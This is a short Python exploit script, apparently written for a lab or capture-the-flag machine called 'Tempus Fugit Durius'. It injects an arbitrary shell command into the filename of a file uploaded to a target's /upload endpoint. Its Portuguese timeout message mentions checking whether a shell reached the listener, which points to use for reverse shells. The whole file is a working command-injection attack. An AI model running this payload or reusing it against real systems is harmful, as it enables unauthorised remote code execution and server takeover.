#!/usr/bin/env python3
"""Probe the Tempus Fugit Durius upload filename command injection."""
import argparse
import html
import re
import requests


def main():
    p = argparse.ArgumentParser()
    p.add_argument("target")
    p.add_argument("command")
    args = p.parse_args()
    s = requests.Session()
    try:
        response = s.post(
            f"http://{args.target}/upload",
            files={"file": (f"a.txt;{args.command}", b"test\n", "text/plain")},
            timeout=10,
            allow_redirects=True,
        )
    except requests.exceptions.ReadTimeout:
        print("A requisição expirou; confira se a shell chegou ao listener.")
        return
    print(response.status_code, response.url)
    flashes = re.findall(r"<li>(.*?)</li>", response.text, re.DOTALL)
    if flashes:
        for flash in flashes:
            print(html.unescape(flash).strip())
    else:
        print(response.text[-1200:])


if __name__ == "__main__":
    main()
